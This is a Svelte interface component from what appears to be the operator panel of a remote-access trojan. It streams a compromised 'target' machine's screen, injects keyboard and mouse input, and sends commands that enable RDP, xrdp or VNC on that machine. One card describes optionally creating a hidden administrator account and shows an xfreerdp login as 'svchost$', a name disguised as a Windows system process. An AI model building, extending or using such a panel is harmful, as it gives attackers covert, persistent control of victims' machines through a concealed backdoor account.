<script>
  export let currentPlatform
  export let isDragging
  export let lockedByOther
  export let rdActive
  export let rdCanvas
  export let rdFps
  export let rdHasFrame
  export let rdKeyDown
  export let rdKeyUp
  export let rdMouseDown
  export let rdMouseMove
  export let rdMouseUp
  export let rdRefresh
  export let rdScreenH
  export let rdScreenW
  export let rdScroll
  export let rdStart
  export let rdStop
  export let rdViewerEl
  export let rdWs
  export let selectedSid
  export let triggerCmd
  export let triggerFeedback
</script>

      <div class="remote-wrap">
        <div class="toolbar">
          {#if !rdActive}
            <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={rdStart}>Start Desktop</button>
          {:else}
            <button class="tbtn audio-stop-btn" on:click={rdStop}>DISCONNECT</button>
            {#if rdWs}
              <button class="tbtn" on:click={rdRefresh}>Refresh</button>
              <span class="ok-badge">STREAMING</span>
              <span class="info-txt">{rdFps} fps{rdScreenW ? ` | ${rdScreenW}x${rdScreenH}` : ''}</span>
            {:else}
              <span class="info-txt">Connecting...</span>
            {/if}
          {/if}
          {#if currentPlatform === 'windows'}
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('remote_desktop', 'rdp')}>Enable RDP</button>
          {/if}
          {#if currentPlatform === 'linux'}
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('remote_desktop', 'xrdp')}>Enable xrdp</button>
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('remote_desktop', 'vnc')}>Enable VNC</button>
          {/if}
          {#if triggerFeedback['remote_desktop']}<span class="ok-badge">sent</span>{/if}
        </div>

        {#if rdActive}
        <div class="rd-viewer"
          bind:this={rdViewerEl}
          on:mousedown={rdMouseDown}
          on:mousemove={rdMouseMove}
          on:mouseup={rdMouseUp}
          on:mouseleave={() => { isDragging = false }}
          on:contextmenu|preventDefault={e => { e.currentTarget.focus(); rdMouseDown(e) }}
          on:wheel|preventDefault={rdScroll}
          on:keydown={rdKeyDown}
          on:keyup={rdKeyUp}
          tabindex="0"
          role="application">
          <canvas bind:this={rdCanvas} class="rd-frame"></canvas>
          {#if !rdHasFrame}
            <div class="empty-msg padded rd-waiting">Waiting for first frame...</div>
          {/if}
        </div>
        <div class="rd-hint">Click/drag to interact. Right-click supported. Focus the viewer then type to send keyboard input.</div>
        {:else}
        <div class="remote-cards">
          <div class="remote-card">
            <div class="remote-card-title">Built-in Desktop</div>
            <div class="remote-card-desc">Real-time screen streaming with JPEG compression. Click/type on the viewer to inject mouse and keyboard input. Uses a dedicated TCP stream for low-latency frames.</div>
          </div>
          {#if currentPlatform === 'windows'}
          <div class="remote-card">
            <div class="remote-card-title">Enable RDP</div>
            <div class="remote-card-desc">Enables OS Remote Desktop, opens port 3389, optionally creates hidden admin. Requires admin on target.</div>
            <code class="remote-cmd">xfreerdp /v:TARGET_IP /u:svchost$ /p:PASSWORD</code>
          </div>
          {/if}
          {#if currentPlatform === 'linux'}
          <div class="remote-card">
            <div class="remote-card-title">Enable xrdp</div>
            <div class="remote-card-desc">Installs and starts xrdp on the target. Opens port 3389. Requires root or sudo access.</div>
            <code class="remote-cmd">xfreerdp /v:TARGET_IP /u:USERNAME /p:PASSWORD</code>
          </div>
          <div class="remote-card">
            <div class="remote-card-title">Enable VNC</div>
            <div class="remote-card-desc">Starts x11vnc on the target's current X display. Opens port 5900. Requires an active X session.</div>
            <code class="remote-cmd">vncviewer TARGET_IP:5900</code>
          </div>
          {/if}
        </div>
        {/if}
      </div>

<style>
  .toolbar {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.5rem 0.75rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
    flex-wrap: wrap;
    background: var(--bg-2);
  }
  .text-file-wrap, .audio-wrap, .exfil-wrap, .payload-wrap, .load-wrap, .files-wrap, .remote-wrap {
    flex: 1; overflow-y: auto; display: flex; flex-direction: column
  }
  .audio-stop-btn:not(:disabled) {
    border-color: rgba(239, 68, 68, 0.4);
    color: var(--red, #ef4444);
  }
  .audio-stop-btn:hover:not(:disabled) {
    border-color: rgba(239, 68, 68, 0.7) !important;
    color: #ef4444 !important;
    background: rgba(239, 68, 68, 0.08) !important;
  }
  .remote-cards {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(280px, 1fr));
    gap: 0.75rem;
    padding: 0.75rem;
    overflow-y: auto;
    flex: 1;
  }
  .remote-card {
    background: var(--bg-2);
    border: 1px solid var(--border);
    border-radius: 8px;
    padding: 0.8rem;
    display: flex;
    flex-direction: column;
    gap: 0.4rem;
  }
  .remote-card-title {
    font-family: var(--mono);
    font-size: 0.78rem;
    font-weight: 700;
    color: var(--text);
  }
  .remote-card-desc {
    font-size: 0.75rem;
    color: var(--text-3);
    line-height: 1.5;
  }
  .rd-viewer {
    flex: 1;
    display: flex;
    align-items: flex-start;
    justify-content: center;
    background: #000;
    border: 1px solid var(--border);
    border-radius: 6px;
    overflow: hidden;
    cursor: crosshair;
    outline: none;
    min-height: 300px;
    position: relative;
  }
  .rd-viewer:focus { border-color: var(--text-3) }
  .rd-frame {
    max-width: 100%;
    max-height: calc(100vh - 180px);
    object-fit: contain;
    user-select: none;
    pointer-events: none;
    image-rendering: auto;
  }
  .rd-waiting {
    position: absolute;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
  }
  .rd-hint {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--text-3);
    margin-top: 0.3rem;
    text-align: center;
  }
  .remote-cmd {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--green);
    background: rgba(74,222,128,0.06);
    padding: 5px 8px;
    border-radius: 4px;
    border: 1px solid rgba(74,222,128,0.15);
    word-break: break-all;
    display: block;
    margin-top: 0.2rem;
  }


  .filter-sess-btn.active {
    border-color: var(--text-3);
    color: var(--text);
    background: rgba(255,255,255,0.04);
  }
  .stab.active { color: var(--text); border-bottom-color: var(--accent) }
  .stab.cap-missing.active { color: var(--text-3); border-bottom-color: #555; opacity: 0.8 }
  .tag-filter-btn.active {
    border-color: var(--text-3);
    color: var(--text);
    background: rgba(255,255,255,0.04);
  }
  .upload-lbl.disabled { opacity: 0.4; cursor: not-allowed }
  .preset-toggle-btn.active { color: var(--accent); border-color: var(--accent); }
</style>
